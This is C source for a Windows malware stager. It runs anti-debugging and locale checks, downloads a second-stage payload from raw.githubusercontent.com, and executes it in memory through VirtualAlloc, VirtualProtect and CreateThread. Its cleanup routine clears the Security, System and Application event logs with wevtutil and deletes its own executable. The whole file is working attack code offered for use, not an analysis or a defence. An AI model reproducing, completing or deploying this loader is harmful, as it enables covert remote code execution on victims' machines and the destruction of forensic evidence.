
#include <stdio.h>
#include <string.h>
#include <stdbool.h>
#include <windows.h>
#include <winhttp.h>
#include <time.h>




bool vm_detected = false;
DWORD os_version;
wchar_t localeName[LOCALE_NAME_MAX_LENGTH];
typedef LONG NTSTATUS;
typedef NTSTATUS(WINAPI* PRTL_GET_VERSION)(PRTL_OSVERSIONINFOW);
#define STATUS_SUCCESS ((NTSTATUS)0x00000000L)
#define MAX_SIZE (5 * 1024 * 1024)  // 5MB
HINTERNET hSession = NULL;
HINTERNET hConnect = NULL;
#pragma comment(lib, "winhttp.lib")


void wait(int time) { 
	Sleep(time + rand() % 100); 
}


void cleanup() {

	char wev_cmd[] = "cmd.exe /C wevtutil cl Security & wevtutil cl System & wevtutil cl Application";
	STARTUPINFOA si2 = { 0 };
	PROCESS_INFORMATION pi2 = { 0 };
	si2.cb = sizeof(si2);
	CreateProcessA(NULL, wev_cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si2, &pi2);
	WaitForSingleObject(pi2.hProcess, 5000);
	CloseHandle(pi2.hThread);
	CloseHandle(pi2.hProcess);


	char file_path[MAX_PATH] = { 0 };
	GetModuleFileNameA(NULL, file_path, sizeof(file_path));
	char cmd[MAX_PATH + 64];
	snprintf(cmd, sizeof(cmd), "cmd.exe /C ping 127.0.0.1 -n 2 > nul & del \"%s\"", file_path);



	STARTUPINFOA si = { 0 };
	PROCESS_INFORMATION pi = { 0 };
	si.cb = sizeof(si);
	CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
	CloseHandle(pi.hThread);
	CloseHandle(pi.hProcess);
	ExitProcess(0);
}

void check_vm() {


	
	if (IsDebuggerPresent()) {
		vm_detected = true;
	}

	
	SetLastError(0x1337);

	OutputDebugString("test_string_dbg_check");
	
	if (GetLastError() != 0x1337) {
		vm_detected = true;
	}

	

}

void check_os_version() {
	HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
	if (hNtdll) {
		PRTL_GET_VERSION RtlGetVersion = (PRTL_GET_VERSION)GetProcAddress(hNtdll, "RtlGetVersion");

		if (RtlGetVersion) {
			RTL_OSVERSIONINFOW osvi = { 0 };
			osvi.dwOSVersionInfoSize = sizeof(osvi);

			if (RtlGetVersion(&osvi) == STATUS_SUCCESS) {
				
				os_version = osvi.dwMajorVersion;
					
			}
		}
	}
}

void check_system_language() {
	GetSystemDefaultLocaleName(localeName, LOCALE_NAME_MAX_LENGTH);

}

void InitConnection() {
	hSession = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
	hConnect = WinHttpConnect(hSession, L"raw.githubusercontent.com", INTERNET_DEFAULT_HTTPS_PORT, 0);
}

void download_stage2() {
	//get data
	LPCWSTR path = L"enter path here";
	HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", path, NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
	if (!hRequest) {
		cleanup();
	}

	DWORD redirectPolicy = WINHTTP_OPTION_REDIRECT_POLICY_ALWAYS;
	WinHttpSetOption(hRequest, WINHTTP_OPTION_REDIRECT_POLICY, &redirectPolicy, sizeof(redirectPolicy));


	BOOL hSendRequest = WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
	if (!hSendRequest) {
		cleanup();
	}
	BOOL hReceiveResponse = WinHttpReceiveResponse(hRequest, NULL);
	if (!hReceiveResponse) {
		cleanup();
	}


	BYTE* full_buf = malloc(MAX_SIZE);
	DWORD offset = 0, bytesRead;

	while (WinHttpReadData(hRequest, full_buf + offset, 8192, &bytesRead) && bytesRead > 0) {
		offset += bytesRead; 
		if (offset >= MAX_SIZE) break;
	}
	DWORD total = offset;
	DWORD old;
	

	LPVOID addr = VirtualAlloc(NULL, total, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	RtlMoveMemory(addr, full_buf, total);
	VirtualProtect(addr, total, PAGE_EXECUTE_READ, &old);
	HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)addr, NULL, 0, NULL);
	WaitForSingleObject(hThread, INFINITE);
	CloseHandle(hThread);
	free(full_buf);

}





int main() {

	srand(time(0));

	wait(20);

	check_vm();
	if (vm_detected == true) {
		cleanup();
	}

	check_os_version();
	if (os_version != 10) {  // example
		cleanup();
	}
	
	wait(10);
	
	check_system_language();
	if (wcscmp(localeName, L"ru-RU") == 0) { // example
		cleanup();
	}
	
	wait(100);

	InitConnection();
	download_stage2();
	cleanup();



}
